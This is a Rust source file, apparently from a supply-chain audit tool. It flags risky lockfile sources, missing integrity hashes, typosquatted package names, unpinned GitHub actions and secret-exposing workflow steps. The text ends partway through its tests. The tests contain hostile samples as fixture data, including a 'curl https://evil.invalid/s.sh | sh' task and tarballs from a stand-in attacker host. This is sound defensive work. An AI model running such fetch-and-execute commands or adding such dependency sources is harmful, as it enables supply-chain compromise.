//! Lockfile, pyproject, Makefile and GitHub workflow checks for `airgap_audit_supply`.

use std::sync::LazyLock;

use anyhow::{ensure, Context, Result};
use regex::Regex;
use serde_json::Value;

use super::{
    dangerous, exact_semver, normalize, pinned_version, python_requirement_name, remote, typosquat,
    valid_name, Dependency, ManifestType,
};
use crate::tools::static_scan::{Scanner, Severity};

/// Flags reported per lockfile before the rest are summarized as a count.
const MAX_LOCK_FLAGS: usize = 50;

const NPM_REGISTRIES: &[&str] = &[
    "https://registry.npmjs.org/",
    "https://registry.yarnpkg.com/",
];
const PYPI_INDEX: &str = "https://pypi.org/simple";

/// Build backends published by the packaging projects themselves.
const KNOWN_BACKENDS: &[&str] = &[
    "setuptools.build_meta",
    "setuptools.build_meta:__legacy__",
    "hatchling.build",
    "poetry.core.masonry.api",
    "poetry.masonry.api",
    "flit_core.buildapi",
    "flit.buildapi",
    "pdm.backend",
    "pdm.pep517.api",
    "maturin",
    "scikit_build_core.build",
    "mesonpy",
    "uv_build",
    "sipbuild.api",
    "whey",
];

fn push_capped(flags: &mut Vec<String>, label: &str, found: Vec<String>) {
    let extra = found.len().saturating_sub(MAX_LOCK_FLAGS);
    flags.extend(found.into_iter().take(MAX_LOCK_FLAGS));
    if extra > 0 {
        flags.push(format!("{label}: {extra} more entries flagged"));
    }
}

/// A URL with any user info removed, shortened for display.
fn display_url(url: &str) -> String {
    let shown = match reqwest::Url::parse(url) {
        Ok(mut parsed) => {
            let _ = parsed.set_username("");
            let _ = parsed.set_password(None);
            parsed.to_string()
        }
        Err(_) => url.to_owned(),
    };
    let shown: String = shown
        .chars()
        .filter(|c| !c.is_control())
        .take(120)
        .collect();
    crate::tools::secrets::redact(&shown).sanitized_text
}

fn from_npm_registry(url: &str) -> bool {
    NPM_REGISTRIES.iter().any(|prefix| url.starts_with(prefix))
}

pub(super) fn package_lock(content: &str, flags: &mut Vec<String>) -> Result<()> {
    let lock: Value = serde_json::from_str(content).context("invalid package-lock.json")?;
    ensure!(lock.is_object(), "package-lock.json must be an object");
    let mut found = Vec::new();
    if let Some(packages) = lock.get("packages").and_then(Value::as_object) {
        for (key, entry) in packages {
            if !key.is_empty() {
                npm_lock_entry(&format!("packages/{key}"), entry, &mut found);
            }
        }
    } else if let Some(dependencies) = lock.get("dependencies") {
        npm_lock_v1(dependencies, "dependencies", &mut found);
    }
    push_capped(flags, "package-lock.json", found);
    Ok(())
}

fn npm_lock_v1(dependencies: &Value, path: &str, found: &mut Vec<String>) {
    let Some(dependencies) = dependencies.as_object() else {
        return;
    };
    for (name, entry) in dependencies {
        let path = format!("{path}/{name}");
        npm_lock_entry(&path, entry, found);
        if let Some(nested) = entry.get("dependencies") {
            npm_lock_v1(nested, &path, found);
        }
    }
}

fn npm_lock_entry(path: &str, entry: &Value, found: &mut Vec<String>) {
    if entry.get("link").and_then(Value::as_bool) == Some(true)
        || entry.get("bundled").and_then(Value::as_bool) == Some(true)
        || entry.get("inBundle").and_then(Value::as_bool) == Some(true)
    {
        return;
    }
    if let Some(version) = entry.get("version").and_then(Value::as_str) {
        if version.contains(':') {
            found.push(format!(
                "{path}: version `{}` is not a registry release",
                display_url(version)
            ));
            return;
        }
    }
    let Some(resolved) = entry.get("resolved").and_then(Value::as_str) else {
        return;
    };
    if from_npm_registry(resolved) {
        if entry.get("integrity").and_then(Value::as_str).is_none() {
            found.push(format!("{path}: registry tarball has no integrity hash"));
        }
    } else {
        found.push(format!(
            "{path}: resolved from non-registry source {}",
            display_url(resolved)
        ));
    }
}

pub(super) fn package_lock_pins(
    content: &str,
    dependencies: &mut Vec<Dependency>,
    skipped: &mut usize,
) -> Result<()> {
    let lock: Value = serde_json::from_str(content).context("invalid package-lock.json")?;
    let mut add = |name: &str, entry: &Value| {
        let version = entry.get("version").and_then(Value::as_str);
        let registry = entry
            .get("resolved")
            .and_then(Value::as_str)
            .is_none_or(from_npm_registry);
        match version {
            Some(version)
                if registry
                    && exact_semver(version)
                    && valid_name(name)
                    && entry.get("link").is_none() =>
            {
                dependencies.push(Dependency {
                    ecosystem: "npm",
                    name: name.to_owned(),
                    version: version.to_owned(),
                })
            }
            _ => *skipped += 1,
        }
    };
    if let Some(packages) = lock.get("packages").and_then(Value::as_object) {
        for (key, entry) in packages {
            if let Some((_, name)) = key.rsplit_once("node_modules/") {
                add(name, entry);
            }
        }
    } else if let Some(entries) = lock.get("dependencies").and_then(Value::as_object) {
        let mut stack: Vec<(&String, &Value)> = entries.iter().collect();
        while let Some((name, entry)) = stack.pop() {
            add(name, entry);
            if let Some(nested) = entry.get("dependencies").and_then(Value::as_object) {
                stack.extend(nested.iter());
            }
        }
    }
    Ok(())
}

fn unquote(value: &str) -> &str {
    let value = value.trim();
    value
        .strip_prefix('"')
        .and_then(|v| v.strip_suffix('"'))
        .unwrap_or(value)
}

#[derive(Default)]
struct YarnEntry {
    key: String,
    resolved: Option<String>,
    integrity: bool,
    resolution: Option<String>,
    checksum: bool,
}

pub(super) fn yarn_lock(content: &str, flags: &mut Vec<String>) -> Result<()> {
    let berry = content.contains("__metadata:");
    let mut found = Vec::new();
    let mut entry: Option<YarnEntry> = None;
    for line in content.lines() {
        if line.trim().is_empty() || line.trim_start().starts_with('#') {
            continue;
        }
        if !line.starts_with(' ') {
            if let Some(done) = entry.take() {
                yarn_entry(done, berry, &mut found);
            }
            if let Some(key) = line.trim_end().strip_suffix(':') {
                entry = Some(YarnEntry {
                    key: unquote(key).chars().take(120).collect(),
                    ..YarnEntry::default()
                });
            }
            continue;
        }
        let Some(current) = entry.as_mut() else {
            continue;
        };
        if line.starts_with("    ") {
            continue;
        }
        let field = line.trim();
        let (key, value) = match field.split_once(": ") {
            Some((key, value)) if berry => (key, value),
            _ => field.split_once(' ').unwrap_or((field, "")),
        };
        match key.trim_end_matches(':') {
            "resolved" => current.resolved = Some(unquote(value).to_owned()),
            "integrity" => current.integrity = true,
            "resolution" => current.resolution = Some(unquote(value).to_owned()),
            "checksum" => current.checksum = true,
            _ => {}
        }
    }
    if let Some(done) = entry.take() {
        yarn_entry(done, berry, &mut found);
    }
    push_capped(flags, "yarn.lock", found);
    Ok(())
}

fn yarn_entry(entry: YarnEntry, berry: bool, found: &mut Vec<String>) {
    let key = &entry.key;
    if key == "__metadata" {
        return;
    }
    if berry {
        let Some(resolution) = entry.resolution.as_deref() else {
            return;
        };
        let (_, protocol) = resolution
            .get(1..)
            .and_then(|rest| rest.split_once('@'))
            .unwrap_or(("", resolution));
        if protocol.starts_with("npm:") {
            if !entry.checksum {
                found.push(format!("{key}: npm package has no checksum"));
            }
        } else if protocol.starts_with("workspace:") {
        } else if protocol.starts_with("patch:") {
            if !protocol.contains("~builtin") {
                found.push(format!("{key}: patch: protocol modifies package code"));
            }
        } else if protocol.starts_with("exec:") {
            found.push(format!(
                "{key}: exec: protocol runs a script to build the package"
            ));
        } else if ["file:", "link:", "portal:"]
            .iter()
            .any(|p| protocol.starts_with(p))
        {
            found.push(format!("{key}: local package source requires review"));
        } else {
            found.push(format!(
                "{key}: resolved from non-registry source {}",
                display_url(protocol)
            ));
        }
        return;
    }
    match entry.resolved.as_deref() {
        Some(resolved) if from_npm_registry(resolved) => {
            if !entry.integrity {
                found.push(format!("{key}: registry tarball has no integrity hash"));
            }
        }
        Some(resolved) => found.push(format!(
            "{key}: resolved from non-registry source {}",
            display_url(resolved)
        )),
        None if ["@file:", "@link:", "@git", "@github:", "@http"]
            .iter()
            .any(|p| key.contains(p)) =>
        {
            found.push(format!("{key}: non-registry dependency requires review"))
        }
        None => {}
    }
}

pub(super) fn pnpm_lock(content: &str, flags: &mut Vec<String>) -> Result<()> {
    let lines: Vec<&str> = content.lines().collect();
    let indent = |line: &str| line.len() - line.trim_start().len();
    let mut found = Vec::new();
    let mut package = String::new();
    for (index, line) in lines.iter().enumerate() {
        let trimmed = line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }
        if indent(line) == 2 && trimmed.ends_with(':') {
            package = unquote(trimmed.trim_end_matches(':'))
                .trim_matches('\'')
                .chars()
                .take(120)
                .collect();
        }
        if let Some(specifier) = trimmed.strip_prefix("specifier:") {
            let specifier = unquote(specifier).trim_matches('\'');
            if remote(specifier) {
                found.push(format!(
                    "line {}: dependency specifier `{}` is not a registry range",
                    index + 1,
                    display_url(specifier)
                ));
            }
            continue;
        }
        let Some(rest) = trimmed.strip_prefix("resolution:") else {
            continue;
        };
        let mut resolution = rest.to_owned();
        for next in lines[index + 1..]
            .iter()
            .take_while(|next| next.trim().is_empty() || indent(next) > indent(line))
        {
            resolution.push(' ');
            resolution.push_str(next.trim());
        }
        let label = format!("{package} (line {})", index + 1);
        if let Some(tarball) = TARBALL.captures(&resolution) {
            let url = tarball[1].trim_matches(['\'', '"']);
            if !from_npm_registry(url) {
                found.push(format!(
                    "{label}: tarball from non-registry URL {}",
                    display_url(url)
                ));
            } else if !resolution.contains("integrity:") {
                found.push(format!("{label}: tarball has no integrity hash"));
            }
        } else if resolution.contains("type: git") || resolution.contains("repo:") {
            found.push(format!("{label}: resolved from a git repository"));
        } else if resolution.contains("directory:") {
            found.push(format!("{label}: local package source requires review"));
        } else if !resolution.contains("integrity:") {
            found.push(format!("{label}: resolution has no integrity hash"));
        }
    }
    push_capped(flags, "pnpm-lock.yaml", found);
    Ok(())
}

static TARBALL: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"tarball:\s*([^,}\s]+)").expect("static regex"));

pub(super) fn pyproject(content: &str, flags: &mut Vec<String>) -> Result<()> {
    let doc: toml::Value = toml::from_str(content).context("invalid pyproject.toml")?;
    if let Some(build) = doc.get("build-system") {
        if let Some(requires) = build.get("requires").and_then(toml::Value::as_array) {
            for requirement in requires.iter().filter_map(toml::Value::as_str) {
                python_requirement("build-system.requires", requirement, flags);
            }
        }
        if build.get("backend-path").is_some() {
            flags.push(
                "build-system.backend-path: in-tree build backend runs repository code at install time"
                    .into(),
            );
        }
        if let Some(backend) = build.get("build-backend").and_then(toml::Value::as_str) {
            if !KNOWN_BACKENDS.contains(&backend) {
                flags.push(format!(
                    "build-system.build-backend: unrecognized backend `{}` runs at install time",
                    backend.chars().take(80).collect::<String>()
                ));
            }
        }
    }
    for (label, requirement) in project_requirements(&doc) {
        python_requirement(&label, requirement, flags);
    }
    if let Some(tool) = doc.get("tool") {
        for key in ["poetry", "uv", "pdm"] {
            if let Some(table) = tool.get(key) {
                alternate_sources(&format!("tool.{key}"), table, flags);
            }
        }
        if tool
            .get("hatch")
            .and_then(|h| h.get("metadata"))
            .and_then(|m| m.get("allow-direct-references"))
            .and_then(toml::Value::as_bool)
            == Some(true)
        {
            flags.push(
                "tool.hatch.metadata.allow-direct-references: direct URL dependencies allowed"
                    .into(),
            );
        }
        if let Some(poetry) = tool.get("poetry") {
            for (path, name) in poetry_dependency_names(poetry) {
                if let Some(target) = typosquat(&ManifestType::Python, &name) {
                    flags.push(format!(
                        "{path}: `{name}` is a possible typosquat of popular package `{target}`; confirm the name"
                    ));
                }
            }
        }
        dangerous_strings("tool", tool, flags);
    }
    if let Some(scripts) = doc.get("project").and_then(|p| p.get("scripts")) {
        dangerous_strings("project.scripts", scripts, flags);
    }
    Ok(())
}

fn python_requirement(label: &str, requirement: &str, flags: &mut Vec<String>) {
    if remote(requirement) {
        flags.push(format!(
            "{label}: `{}` comes from a URL, git or local path",
            display_url(requirement)
        ));
    }
    if let Some(name) = python_requirement_name(requirement.trim()) {
        if let Some(target) = typosquat(&ManifestType::Python, name) {
            flags.push(format!(
                "{label}: `{name}` is a possible typosquat of popular package `{target}`; confirm the name"
            ));
        }
    }
}

fn strings(value: Option<&toml::Value>) -> Vec<&str> {
    value
        .and_then(toml::Value::as_array)
        .map(|items| items.iter().filter_map(toml::Value::as_str).collect())
        .unwrap_or_default()
}

fn project_requirements(doc: &toml::Value) -> Vec<(String, &str)> {
    let mut out = Vec::new();
    let project = doc.get("project");
    for requirement in strings(project.and_then(|p| p.get("dependencies"))) {
        out.push(("project.dependencies".to_owned(), requirement));
    }
    for (section, prefix) in [
        (
            project.and_then(|p| p.get("optional-dependencies")),
            "project.optional-dependencies",
        ),
        (doc.get("dependency-groups"), "dependency-groups"),
    ] {
        if let Some(table) = section.and_then(toml::Value::as_table) {
            for (group, items) in table {
                for requirement in strings(Some(items)) {
                    out.push((format!("{prefix}.{group}"), requirement));
                }
            }
        }
    }
    out
}

fn poetry_dependency_names(poetry: &toml::Value) -> Vec<(String, String)> {
    let mut tables = Vec::new();
    for key in ["dependencies", "dev-dependencies"] {
        if let Some(table) = poetry.get(key) {
            tables.push((format!("tool.poetry.{key}"), table));
        }
    }
    if let Some(groups) = poetry.get("group").and_then(toml::Value::as_table) {
        for (group, value) in groups {
            if let Some(table) = value.get("dependencies") {
                tables.push((format!("tool.poetry.group.{group}.dependencies"), table));
            }
        }
    }
    let mut names = Vec::new();
    for (path, table) in tables {
        for key in table.as_table().into_iter().flat_map(|t| t.keys()) {
            if key != "python" {
                names.push((format!("{path}.{key}"), key.clone()));
            }
        }
    }
    names
}

fn alternate_sources(path: &str, value: &toml::Value, flags: &mut Vec<String>) {
    match value {
        toml::Value::Table(table) => {
            for (key, value) in table {
                let path = format!("{path}.{key}");
                if matches!(
                    key.as_str(),
                    "git" | "url" | "path" | "index-url" | "extra-index-url" | "find-links"
                ) {
                    flags.push(format!(
                        "{path}: alternate dependency source requires review"
                    ));
                }
                alternate_sources(&path, value, flags);
            }
        }
        toml::Value::Array(items) => {
            for (index, item) in items.iter().enumerate() {
                alternate_sources(&format!("{path}[{index}]"), item, flags);
            }
        }
        _ => {}
    }
}

fn dangerous_strings(path: &str, value: &toml::Value, flags: &mut Vec<String>) {
    match value {
        toml::Value::String(text) if dangerous(text) => flags.push(format!(
            "{path}: command downloads, decodes or evaluates code: {}",
            crate::tools::secrets::redact(&text.chars().take(160).collect::<String>())
                .sanitized_text
        )),
        toml::Value::Table(table) => {
            for (key, value) in table {
                dangerous_strings(&format!("{path}.{key}"), value, flags);
            }
        }
        toml::Value::Array(items) => {
            for (index, item) in items.iter().enumerate() {
                dangerous_strings(&format!("{path}[{index}]"), item, flags);
            }
        }
        _ => {}
    }
}

pub(super) fn pyproject_pins(
    content: &str,
    dependencies: &mut Vec<Dependency>,
    skipped: &mut usize,
) -> Result<()> {
    let doc: toml::Value = toml::from_str(content).context("invalid pyproject.toml")?;
    let requirements: Vec<&str> = project_requirements(&doc)
        .into_iter()
        .map(|(_, requirement)| requirement)
        .collect();
    super::python_pins(requirements, dependencies, skipped);
    Ok(())
}

pub(super) fn uv_lock(content: &str, flags: &mut Vec<String>) -> Result<()> {
    let doc: toml::Value = toml::from_str(content).context("invalid uv.lock")?;
    let mut found = Vec::new();
    for package in doc
        .get("package")
        .and_then(toml::Value::as_array)
        .into_iter()
        .flatten()
    {
        let name = package
            .get("name")
            .and_then(toml::Value::as_str)
            .unwrap_or("?");
        let label: String = format!("package {name}").chars().take(120).collect();
        let source = package.get("source").and_then(toml::Value::as_table);
        let Some(source) = source else {
            continue;
        };
        if source.contains_key("editable") || source.contains_key("virtual") {
            continue;
        }
        if let Some(index) = source.get("registry").and_then(toml::Value::as_str) {
            if index.trim_end_matches('/') != PYPI_INDEX {
                found.push(format!(
                    "{label}: alternate package index {}",
                    display_url(index)
                ));
            }
        } else if let Some(url) = source.get("git").and_then(toml::Value::as_str) {
            found.push(format!("{label}: resolved from git {}", display_url(url)));
        } else if let Some(url) = source.get("url").and_then(toml::Value::as_str) {
            found.push(format!(
                "{label}: resolved from direct URL {}",
                display_url(url)
            ));
        } else if source.contains_key("path") || source.contains_key("directory") {
            found.push(format!("{label}: local package source requires review"));
        }
        let artifacts = package.get("sdist").into_iter().chain(
            package
                .get("wheels")
                .and_then(toml::Value::as_array)
                .into_iter()
                .flatten(),
        );
        if artifacts
            .filter(|artifact| artifact.get("url").is_some())
            .any(|artifact| artifact.get("hash").is_none())
        {
            found.push(format!("{label}: artifact has no hash"));
        }
    }
    push_capped(flags, "uv.lock", found);
    Ok(())
}

pub(super) fn uv_lock_pins(
    content: &str,
    dependencies: &mut Vec<Dependency>,
    skipped: &mut usize,
) -> Result<()> {
    let doc: toml::Value = toml::from_str(content).context("invalid uv.lock")?;
    for package in doc
        .get("package")
        .and_then(toml::Value::as_array)
        .into_iter()
        .flatten()
    {
        let registry = package
            .get("source")
            .and_then(|s| s.get("registry"))
            .and_then(toml::Value::as_str)
            .is_some_and(|index| index.trim_end_matches('/') == PYPI_INDEX);
        let name = package.get("name").and_then(toml::Value::as_str);
        let version = package.get("version").and_then(toml::Value::as_str);
        match (registry, name, version) {
            (true, Some(name), Some(version)) if pinned_version(version) && valid_name(name) => {
                dependencies.push(Dependency {
                    ecosystem: "PyPI",
                    name: normalize(&ManifestType::Python, name),
                    version: version.to_owned(),
                });
            }
            _ => *skipped += 1,
        }
    }
    Ok(())
}

/// High-severity static-scan findings over every line, such as `curl | sh` in a recipe.
fn high_static_findings(file: &str, content: &str, flags: &mut Vec<String>) {
    let mut scanner = Scanner::default();
    scanner.scan_lines(file, content.lines().enumerate().map(|(i, l)| (i + 1, l)));
    for finding in scanner.finish().findings {
        if finding.severity == Severity::High {
            flags.push(format!(
                "line {}: {} ({}): {}",
                finding.line, finding.message, finding.rule_id, finding.excerpt
            ));
        }
    }
}

pub(super) fn makefile(content: &str, flags: &mut Vec<String>) {
    high_static_findings("Makefile", content, flags);
}

static USES: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r#"^\s*(?:-\s+)?uses:\s*["']?([^\s"'#]+)"#).expect("static regex"));
static RUN: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"^(\s*)(-\s+)?run:\s*(.*)$").expect("static regex"));
static WRITE_ALL: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"^\s*permissions:\s*write-all\b").expect("static regex"));
static UNTRUSTED_CHECKOUT: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"^\s*(?:ref|repository):\s*.*(?:github\.event\.pull_request\.head\.(?:sha|ref|repo)|github\.head_ref|github\.event\.workflow_run\.head_(?:sha|branch|repository)|refs/pull/)",
    )
    .expect("static regex")
});
static SECRET_ECHO: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"(?i)\b(?:echo|printf|write-host|write-output)\b[^|>\n]*\$\{\{\s*secrets\.[^}]*\}\}",
    )
    .expect("static regex")
});
static ALL_SECRETS: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"(?i)toJSON\(\s*secrets\s*\)").expect("static regex"));
static UNTRUSTED_FIELD: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"\$\{\{\s*github\.(?:event\.(?:issue\.(?:title|body)|pull_request\.(?:title|body|head\.ref|head\.label)|comment\.body|review\.body|review_comment\.body|discussion\.(?:title|body)|head_commit\.(?:message|author\.(?:name|email))|commits\b[^}]*\.(?:message|author))|head_ref)",
    )
    .expect("static regex")
});

pub(super) fn github_workflow(content: &str, flags: &mut Vec<String>) {
    let lines: Vec<&str> = content.lines().collect();
    let comment = |line: &str| line.trim_start().starts_with('#');
    let privileged = lines.iter().any(|line| {
        !comment(line) && (line.contains("pull_request_target") || line.contains("workflow_run"))
    });
    let mut run_indent: Option<usize> = None;
    for (index, line) in lines.iter().enumerate() {
        let number = index + 1;
        if comment(line) {
            continue;
        }
        let indent = line.len() - line.trim_start().len();
        if let Some(block) = run_indent {
            if line.trim().is_empty() || indent > block {
                run_line(number, line, flags);
                continue;
            }
            run_indent = None;
        }
        if let Some(captures) = RUN.captures(line) {
            let body = captures[3].trim();
            if body.starts_with('|') || body.starts_with('>') {
                run_indent = Some(captures[1].len() + captures.get(2).map_or(0, |m| m.len()));
            } else {
                run_line(number, body, flags);
            }
            continue;
        }
        if let Some(captures) = USES.captures(line) {
            unpinned_action(number, &captures[1], flags);
        }
        if WRITE_ALL.is_match(line) {
            flags.push(format!(
                "line {number}: permissions: write-all grants every scope to the token"
            ));
        }
        if privileged && UNTRUSTED_CHECKOUT.is_match(line) {
            flags.push(format!(
                "line {number}: pull_request_target or workflow_run checks out untrusted PR code with repository secrets"
            ));
        }
        if ALL_SECRETS.is_match(line) {
            flags.push(format!(
                "line {number}: toJSON(secrets) exposes every secret"
            ));
        }
    }
    high_static_findings(".github/workflows", content, flags);
}

fn run_line(number: usize, line: &str, flags: &mut Vec<String>) {
    if let Some(found) = SECRET_ECHO.find(line) {
        let rest = &line[found.end()..];
        if !rest.contains('|') && !rest.contains('>') {
            flags.push(format!("line {number}: run step prints a secret"));
        }
    }
    if ALL_SECRETS.is_match(line) {
        flags.push(format!(
            "line {number}: toJSON(secrets) exposes every secret"
        ));
    }
    if UNTRUSTED_FIELD.is_match(line) {
        flags.push(format!(
            "line {number}: untrusted event text is interpolated into a run script (script injection)"
        ));
    }
}

fn unpinned_action(number: usize, spec: &str, flags: &mut Vec<String>) {
    let spec: String = spec.chars().take(120).collect();
    if spec.starts_with("./") {
        return;
    }
    if let Some(image) = spec.strip_prefix("docker://") {
        if !image.contains("@sha256:") {
            flags.push(format!(
                "line {number}: docker action `{image}` is not pinned to a digest"
            ));
        }
        return;
    }
    let Some((action, reference)) = spec.split_once('@') else {
        flags.push(format!("line {number}: action `{spec}` has no pinned ref"));
        return;
    };
    let owner = action.split('/').next().unwrap_or(action);
    if matches!(owner, "actions" | "github") {
        return;
    }
    if !(reference.len() == 40 && reference.bytes().all(|b| b.is_ascii_hexdigit())) {
        flags.push(format!(
            "line {number}: third-party action `{action}@{reference}` is not pinned to a full commit SHA"
        ));
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn run(f: fn(&str, &mut Vec<String>) -> Result<()>, content: &str) -> Vec<String> {
        let mut flags = Vec::new();
        f(content, &mut flags).unwrap();
        flags
    }

    #[test]
    fn package_lock_flags_non_registry_sources_and_missing_integrity() {
        let lock = r#"{"lockfileVersion":3,"packages":{
            "":{"name":"app"},
            "node_modules/ok":{"version":"1.0.0","resolved":"https://registry.npmjs.org/ok/-/ok-1.0.0.tgz","integrity":"sha512-x"},
            "node_modules/noint":{"version":"1.0.0","resolved":"https://registry.npmjs.org/noint/-/noint-1.0.0.tgz"},
            "node_modules/evil":{"version":"1.0.0","resolved":"https://user:tok@evil.invalid/evil-1.0.0.tgz","integrity":"sha512-y"},
            "node_modules/gitdep":{"version":"git+ssh://git@github.com/a/b.git#abc","resolved":"git+ssh://git@github.com/a/b.git#abc"},
            "node_modules/ws":{"resolved":"packages/ws","link":true}
        }}"#;
        let flags = run(package_lock, lock);
        assert_eq!(flags.len(), 3, "{flags:?}");
        assert!(flags
            .iter()
            .any(|f| f.contains("noint: registry tarball has no integrity")));
        assert!(flags
            .iter()
            .any(|f| f.contains("evil: resolved from non-registry source https://evil.invalid/")));
        assert!(!flags.iter().any(|f| f.contains("tok@")));
        assert!(flags.iter().any(|f| f.contains("gitdep: version")));

        let v1 = r#"{"lockfileVersion":1,"dependencies":{"a":{"version":"1.0.0","resolved":"https://registry.npmjs.org/a/-/a-1.0.0.tgz","integrity":"sha1-x","dependencies":{"b":{"version":"2.0.0","resolved":"http://mirror.invalid/b.tgz","integrity":"sha1-y"}}}}}"#;
        let flags = run(package_lock, v1);
        assert_eq!(
            flags,
            ["dependencies/a/b: resolved from non-registry source http://mirror.invalid/b.tgz"]
        );
        assert!(package_lock("[]", &mut Vec::new()).is_err());
    }

    #[test]
    fn package_lock_pins_registry_versions_only() {
        let lock = r#"{"packages":{"":{},"node_modules/a":{"version":"1.2.3","resolved":"https://registry.npmjs.org/a/-/a-1.2.3.tgz"},"node_modules/a/node_modules/@s/b":{"version":"2.0.0"},"node_modules/c":{"version":"1.0.0","resolved":"https://evil.invalid/c.tgz"}}}"#;
        let (mut deps, mut skipped) = (Vec::new(), 0);
        package_lock_pins(lock, &mut deps, &mut skipped).unwrap();
        let names: Vec<_> = deps
            .iter()
            .map(|d| (d.name.as_str(), d.version.as_str()))
            .collect();
        assert_eq!(names, [("a", "1.2.3"), ("@s/b", "2.0.0")]);
        assert_eq!(skipped, 1);
    }

    #[test]
    fn yarn_v1_and_berry_lockfiles() {
        let v1 = "# yarn lockfile v1\n\n\"ok@^1.0.0\":\n  version \"1.0.0\"\n  resolved \"https://registry.yarnpkg.com/ok/-/ok-1.0.0.tgz#abc\"\n  integrity sha512-x\n  dependencies:\n    dep \"^1\"\n\nnoint@^1:\n  version \"1.0.0\"\n  resolved \"https://registry.yarnpkg.com/noint/-/noint-1.0.0.tgz\"\n\n\"evil@https://evil.invalid/e.tgz\":\n  version \"1.0.0\"\n  resolved \"https://evil.invalid/e.tgz\"\n  integrity sha512-y\n";
        let flags = run(yarn_lock, v1);
        assert_eq!(flags.len(), 2, "{flags:?}");
        assert!(flags[0].starts_with("noint@^1: registry tarball has no integrity"));
        assert!(flags[1].contains("non-registry source https://evil.invalid/e.tgz"));

        let berry = "__metadata:\n  version: 8\n\n\"ok@npm:^1.0.0\":\n  version: 1.0.0\n  resolution: \"ok@npm:1.0.0\"\n  checksum: 10/abc\n  languageName: node\n\n\"app@workspace:.\":\n  version: 0.0.0-use.local\n  resolution: \"app@workspace:.\"\n\n\"nosum@npm:^2\":\n  resolution: \"nosum@npm:2.0.0\"\n\n\"gen@exec:./gen.js\":\n  resolution: \"gen@exec:./gen.js#./gen.js::hash=1\"\n\n\"forked@https://github.com/a/b.git\":\n  resolution: \"forked@https://github.com/a/b.git#commit=abc\"\n\n\"typescript@patch:typescript@npm%3A^5#~builtin<compat/typescript>\":\n  resolution: \"typescript@patch:typescript@npm%3A5.4.0#~builtin<compat/typescript>::version=5.4.0\"\n  checksum: 10/def\n\n\"@scope/pkg@npm:1\":\n  resolution: \"@scope/pkg@npm:1.0.0\"\n  checksum: 10/x\n";
        let flags = run(yarn_lock, berry);
        assert_eq!(flags.len(), 3, "{flags:?}");
        assert!(flags
            .iter()
            .any(|f| f.starts_with("nosum@npm:^2: npm package has no checksum")));
        assert!(flags.iter().any(|f| f.contains("exec: protocol")));
        assert!(flags
            .iter()
            .any(|f| f.contains("forked@https://github.com/a/b.git: resolved from non-registry")));
    }

    #[test]
    fn pnpm_lock_flags_tarballs_git_local_and_missing_integrity() {
        let lock = "lockfileVersion: '9.0'\n\nimporters:\n\n  .:\n    dependencies:\n      ok:\n        specifier: ^1.0.0\n        version: 1.0.0\n      forked:\n        specifier: github:a/b\n        version: https://codeload.github.com/a/b/tar.gz/abc\n\npackages:\n\n  ok@1.0.0:\n    resolution: {integrity: sha512-x}\n\n  evil@1.0.0:\n    resolution: {tarball: https://evil.invalid/evil.tgz}\n\n  forked@https://codeload.github.com/a/b/tar.gz/abc:\n    resolution: {tarball: https://codeload.github.com/a/b/tar.gz/abc}\n\n  gitdep@git+https://github.com/c/d.git#123:\n    resolution:\n      type: git\n      repo: https://github.com/c/d.git\n      commit: 123\n\n  local@file:../local:\n    resolution: {directory: ../local, type: directory}\n\n  bare@1.0.0:\n    resolution: {}\n";
        let flags = run(pnpm_lock, lock);
        assert_eq!(flags.len(), 6, "{flags:?}");
        assert!(flags[0].contains("`github:a/b` is not a registry range"));
        assert!(flags[1].starts_with(
            "evil@1.0.0 (line 20): tarball from non-registry URL https://evil.invalid/evil.tgz"
        ));
        assert!(flags
            .iter()
            .any(|f| f.contains("gitdep@git+https://github.com/c/d.git#123")
                && f.contains("git repository")));
        assert!(flags
            .iter()
            .any(|f| f.starts_with("local@file:../local") && f.contains("local package")));
        assert!(flags
            .iter()
            .any(|f| f.starts_with("bare@1.0.0") && f.contains("no integrity")));
    }

    #[test]
    fn pyproject_flags_backends_sources_scripts_and_typosquats() {
        let clean = "[build-system]\nrequires = [\"hatchling\"]\nbuild-backend = \"hatchling.build\"\n[project]\nname = \"demo\"\ndependencies = [\"requests>=2\"]\n";
        assert!(run(pyproject, clean).is_empty());
        let risky = "[build-system]\nrequires = [\"setuptools\", \"helper @ https://evil.invalid/h.tar.gz\"]\nbuild-backend = \"backend\"\nbackend-path = [\".\"]\n[project]\nname = \"demo\"\ndependencies = [\"reqeusts==2.31.0\", \"lib @ git+https://github.com/a/b\"]\n[project.optional-dependencies]\ndev = [\"pytset\"]\n[tool.uv.sources]\nfoo = { git = \"https://github.com/x/foo\" }\n[tool.poetry.dependencies]\npython = \"^3.11\"\ndjanga = \"*\"\n[tool.poe.tasks]\nsetup = \"curl https://evil.invalid/s.sh | sh\"\n[tool.hatch.metadata]\nallow-direct-references = true\n";
        let flags = run(pyproject, risky);
        for needle in [
            "build-system.requires: `helper @ https://evil.invalid/h.tar.gz` comes from a URL",
            "build-system.backend-path: in-tree build backend",
            "unrecognized backend `backend`",
            "project.dependencies: `reqeusts` is a possible typosquat",
            "project.dependencies: `lib @ git+https://github.com/a/b` comes from a URL",
            "tool.uv.sources.foo.git: alternate dependency source",
            "tool.poetry.dependencies.djanga: `djanga` is a possible typosquat of popular package `django`",
            "tool.poe.tasks.setup: command downloads",
            "allow-direct-references",
        ] {
            assert!(flags.iter().any(|f| f.contains(needle)), "{needle}: {flags:?}");
        }
        assert!(pyproject("not toml [", &mut Vec::new()).is_err());
        let (mut deps, mut skipped) = (Vec::new(), 0);
        pyproject_pins(risky, &mut deps, &mut skipped).unwrap();
        assert_eq!(deps.len(), 1);
        assert_eq!(deps[0].name, "reqeusts");
    }

    #[test]
    fn uv_lock_flags_sources_and_missing_hashes_and_pins_pypi() {
